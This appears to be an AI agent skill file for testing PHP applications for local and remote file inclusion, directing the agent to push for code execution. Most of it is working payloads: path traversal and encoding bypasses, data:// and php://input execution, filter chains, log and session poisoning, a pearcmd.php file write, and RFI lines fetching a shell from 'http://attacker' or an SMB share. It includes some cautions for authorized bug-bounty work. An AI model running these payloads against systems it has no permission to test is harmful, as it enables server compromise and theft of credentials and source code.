---
name: file-inclusion
description: "LFI/RFI testing. Use when a param feeds include()/require()/template loading (page=, file=, lang=, template=) in PHP-like apps — aim for code execution, not just file read."
metadata:
  user-invocable: "true"
---

# File Inclusion (LFI / RFI)

## Shortcut
If a param is included (not just read), confirm LFI with `../../../../etc/passwd`, then go for RCE: `php://filter` chain to read source, `data://`/`php://input` to execute, or log/session poisoning. If `allow_url_include=On`, use RFI (`?page=http://attacker/shell.txt`). On Windows with wrappers off, use an SMB UNC path.

## Detection
- `?page=../../../../etc/passwd` returns passwd content = LFI. PHP source rendered/blank where you expect code = include (vs raw read).
- `?page=php://filter/convert.base64-encode/resource=index.php` returns base64: your value is used from its start as a file name. It doesn't show an include: a plain read gives the same.
- Include or read? Ask for a .php file of the site itself: its output = include, its source = read (then directory-traversal).

## Payloads
LFI:
```
?page=../../../../etc/passwd
?page=....//....//etc/passwd            # strip-once bypass
?page=../../../etc/passwd%00            # null byte (PHP < 5.3.4)
?page=%252e%252e%252fetc%252fpasswd     # double-encode
```
LFI -> RCE via wrappers (`data://` and `php://input` need `allow_url_include=On`, which is off by default):
```
php://filter/convert.base64-encode/resource=config.php          # read source
data://text/plain;base64,PD9waHAgZWNobyA0ODIxMSo3Oz8+   # <?php echo 48211*7;?> -> 337477
php://input   (+ POST body: <?php echo 48211*7; ?>)
# filter chain: needs an include and the start of the value; no upload, no allow_url_include
php://filter/convert.iconv.<...chain...>/resource=/etc/passwd
```
RFI (needs allow_url_include):
```
?page=http://attacker/shell.txt
?page=\\10.0.0.1\share\shell.php        # Windows SMB when wrappers off
```

## Bypasses
- Path prefix forced: `?page=/var/www/images/../../../../etc/passwd`. Extension appended (`.php`): null byte or `php://filter`.
- `../` stripped once -> `....//`; truncation on very long paths (older PHP).

## Escalation & Impact
- RCE via: PHP wrappers (`data://`, filter-chain), log poisoning (inject PHP into `User-Agent` -> include `/var/log/apache2/access.log`), `/proc/self/environ`, PHP session files, or an uploaded file.
- Demonstrate RCE with `id`; LFI-only, show reading a secret (config/creds).

## Proof
- 337477 or the line of `id` from your code; for reading only, `/etc/hostname`. On a real program don't write into logs or session files: others use them.

## Do not report
- base64 or a file's text as proof of code execution: that is reading.
- A PHP warning with your file name and no content: a lead.

## Tools
- [LFImap](https://github.com/hansmach1ne/LFImap), [fimap](https://github.com/kurobeats/fimap), [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion
- https://highon.coffee/blog/lfi-cheat-sheet/

## Also: a read that becomes code, without an upload
- php://filter on any file read, even file_get_contents: CVE-2024-2961 (glibc below 2.40 without the distribution's patch) turns it into code. On a real program report the read and the package version.
- pearcmd.php (in the official PHP images) with register_argc_argv on: ?page=/usr/local/lib/php/pearcmd.php&+config-create+/<?=48211*7?>+/tmp/q.php , then include /tmp/q.php. It writes a file: ask.
- PHP_SESSION_UPLOAD_PROGRESS in a multipart form with Cookie PHPSESSID=x makes /tmp/sess_x with your text, for a moment: race.
- nginx keeps a large, unfinished body open: /proc/WORKER/fd/N.
- A read with no output: php_filter_chains_oracle_exploit gets it letter by letter; wrapwrap adds text before and after, where JSON or an image is expected.
